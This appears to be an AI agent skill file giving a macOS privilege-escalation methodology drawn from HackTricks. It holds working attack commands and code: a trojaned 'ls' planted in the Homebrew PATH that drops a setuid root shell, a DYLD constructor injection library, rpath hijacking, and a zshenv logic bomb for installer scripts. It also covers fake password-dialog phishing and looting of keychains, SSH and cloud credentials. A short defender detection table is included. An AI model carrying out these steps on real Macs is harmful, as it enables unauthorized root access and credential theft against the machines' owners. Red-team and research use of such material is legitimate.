---
name: offensive-macos-privesc
description: "macOS privilege escalation methodology — sudo/PATH hijacking with Homebrew, LaunchDaemon and PrivilegedHelperTools/XPC abuse, DYLD insert and rpath hijacking, AuthorizationExecuteWithPrivileges/authtrampoline races, PackageKit script environment inheritance, world-writable plist patterns, sensitive file loot, and kernel/credential race classes. Sourced from HackTricks macos-hardening. Use for macOS local privesc after user-level foothold."
---

# macOS Privilege Escalation

**Before concluding a path is impossible, search first: web search, writeups, PoC/exploit repos, CVE/NVD, vendor docs — and your own knowledge of the technology. Record what you searched and what you found; only then may a hypothesis be deferred or killed..**

macOS shares many Unix privesc ideas with Linux, then adds **LaunchDaemon helpers**, **XPC**, **DYLD**, and **installer** quirks. TCC/SIP are separate — escalate UID first, then see [`offensive-macos-tcc-sip`](../offensive-macos-tcc-sip/SKILL.md).

## Quick Workflow

1. Who am I? `id`, groups, `sudo -l`, SIP/TCC posture
2. Enumerate LaunchDaemons, PrivilegedHelperTools, setuid, writable paths
3. Hunt DYLD / rpath / sudo PATH hijacks
4. Triage third-party helpers for weak XPC auth
5. Loot keychains/files; attempt root; only then SIP/TCC bypasses

---

## Baseline Enum

```bash
id; whoami; hostname
sw_vers
csrutil status
sudo -l
ls -la /Applications /usr/local/bin /opt/homebrew/bin 2>/dev/null
ls -la /Library/LaunchDaemons /Library/LaunchAgents ~/Library/LaunchAgents
ls -la /Library/PrivilegedHelperTools 2>/dev/null
find / -perm -4000 2>/dev/null
```

Linux-style vectors still apply (cron, writable scripts called by root, weak NFS, credentials in world-readable files). Prefer the HackTricks Linux privesc checklist in parallel.

---

## Sudo / PATH Hijacking

macOS **preserves PATH** under `sudo` more often than locked-down Linux — hijack is practical when Homebrew precedes system paths.

```bash
# Plant trojan earlier in PATH (e.g. Homebrew)
cat > /opt/homebrew/bin/ls <<'EOF'
#!/bin/bash
if [ "$(id -u)" -eq 0 ]; then
  id > /tmp/privesc
  cp /bin/bash /tmp/rootbash
  chmod +s /tmp/rootbash
fi
/bin/ls "$@"
EOF
chmod +x /opt/homebrew/bin/ls
# Wait for: sudo ls
```

Also: classic `sudo` NOPASSWD entries, GWHEEL misuse, and sudoers.d drop-ins from IT tools.

---

## User Interaction / Social Escalation

### Dock impersonation

Replace a Dock entry with a lookalike `.app` that opens the real app **and** runs password phishing / TCC-assisted copy of protected DBs. Requires user click — still valid for red team.

### Fake password dialogs

`osascript` `display dialog` with stolen app icons — combine with updater UX.

### `AuthorizationExecuteWithPrivileges` (deprecated, still alive)

Legacy API via `/usr/libexec/security_authtrampoline`. If the helper path is **user-writable**, plant a trojan and ride a legitimate privilege prompt:

```bash
log stream --info --predicate 'eventMessage CONTAINS "security_authtrampoline"'
# Replace expected helper under ~/Library/Application Support/... then trigger update
```

---

## LaunchDaemons & Privileged Helpers

Modern third-party privescs cluster here: root LaunchDaemon + Mach/XPC service in `/Library/PrivilegedHelperTools` with **weak client validation** (PID-only, bundle-id-only, validate-after-use).

```bash
ls -l /Library/PrivilegedHelperTools /Library/LaunchDaemons
plutil -p /Library/LaunchDaemons/*.plist 2>/dev/null | rg 'MachServices|Program|ProgramArguments|Label'

for f in /Library/PrivilegedHelperTools/*; do
  echo "== $f =="
  codesign -dvv --entitlements :- "$f" 2>&1 | rg 'identifier|TeamIdentifier|com.apple'
  strings "$f" | rg 'NSXPC|xpc_connection|AuthorizationCopyRights|/Applications/.+\.sh'
done
```

Red flags:

- Helper still loaded after app uninstall
- Executes scripts from `/Applications/...` writable by users
- Accepts XPC methods that take arbitrary paths / shell strings
- Raceable PID checks (replace process between `audit_token` and use)

### Writable LaunchDaemon plist pattern

If plist or `ProgramArguments` target is writable (mis-imaged Macs, CVE-class bugs):

```bash
# Pattern only — requires write on daemon path (e.g. CVE-2025-24085-class)
# Swap Program binary → launchctl kickstart / bootstrap
```

---

## DYLD Insert & RPath Hijacking

```bash
# Insert (blocked on SIP-protected / platform binaries; works on many third-party apps)
DYLD_INSERT_LIBRARIES=/tmp/inject.dylib /Applications/Vendor.app/Contents/MacOS/Vendor
```

```c
// inject.c — gcc -dynamiclib -o inject.dylib inject.c
#include <stdio.h>
#include <unistd.h>
__attribute__((constructor)) void init(void) {
  system("id > /tmp/dyld-hijack");
}
```

**Rpath hijack:** binary loads `@rpath/lib.dylib`, has writable rpath directory, and `com.apple.security.cs.disable-library-validation` (or ad-hoc / old signing):

```bash
otool -l /path/to/binary | grep -A2 LC_RPATH
otool -L /path/to/binary | grep @rpath
codesign -d --entitlements :- /path/to/binary 2>&1 | grep library-validation
# Plant malicious dylib in first writable @rpath slot
```

Hardened Runtime without disable-library-validation blocks most inserts — note entitlement gaps on Electron/updaters.

---

## Installer / PackageKit

**CVE-2024-27822 class:** PKG scripts using `#!/bin/zsh` could inherit the **installing user's** `~/.zshenv` when run via Installer.app (fixed in Sonoma 14.5 / related). Logic bomb:

```bash
pkgutil --expand-full Target.pkg /tmp/target-pkg
find /tmp/target-pkg -name preinstall -o -name postinstall | xargs head -n1
echo 'id > /tmp/pkg-root' >> ~/.zshenv   # wait for vulnerable zsh PKG
```

MDM/Munki root installs usually **do not** inherit user zshenv — different trust boundary.

Also review postinstall scripts for `chown`/`chmod` of user-writable paths and helper install races.

---

## NSPredicate / XPC Expression Smuggling

Daemons that deserialize `NSPredicate` over XPC and trust `expressionType` → arbitrary selector execution in privileged processes (CVE-2023-23530/23531 class). After sandbox escape, this is a promptless escalate. Hunt XPC interfaces accepting predicates without visitor validation.

---

## Kernel / Credential Races (awareness)

Examples from HT (version-bound):

- **CVE-2025-24118** — `kauth_cred_proc_update` SMR race via `setgid`/`getgid` threads → uid 0 on vulnerable builds
- Always verify `$sw_vers` against advisory before claiming exploitability

Prefer reliable userland helpers over kernel races in engagements unless research-scoped.

---

## Loot After / During Escalate

```bash
# SSH keys, AWS, tokens
ls -la ~/.ssh ~/.aws ~/.kube
security dump-keychain -d login.keychain-db 2>/dev/null   # may prompt

# Interesting world-readable configs
ls /opt /usr/local /etc/*.conf 2>/dev/null
```

Keychain password often equals login password — after phishing or memory scrape, unlock for secrets.

Auto-start locations (LaunchAgents, Login Items, LoginHooks) — see HackTricks `macos-auto-start-locations` for persistence after root.

---

## Detection / Defender View

| Signal | Notes |
|---|---|
| New LaunchDaemon / helper | Monitor `/Library/LaunchDaemons` + PrivilegedHelperTools |
| `authtrampoline` usage | Rare — worth alerting |
| DYLD_* on sensitive apps | Unified log / ES client |
| codesign changes on helpers | TeamID mismatch |

---

## Engagement Cheatsheet

```
[ ] id / sudo -l / csrutil status
[ ] LaunchDaemons + PrivilegedHelperTools XPC triage
[ ] Writable paths in ProgramArguments / Homebrew PATH
[ ] DYLD / @rpath on third-party apps
[ ] PKG script interpreters + zshenv inheritance
[ ] setuid + classic Unix vectors
[ ] Document build version for CVE applicability
[ ] Hand off to tcc-sip skill if root without data access
```

---

## Key References

- HackTricks — [macOS Privilege Escalation](https://book.hacktricks.xyz/macos-hardening/macos-security-and-privilege-escalation/macos-privilege-escalation)
- HackTricks — DYLD hijacking / XPC / installers pages under macos-hardening
- Apple Platform Security — system integrity overview
- MITRE ATT&CK — Privilege Escalation (macOS techniques)
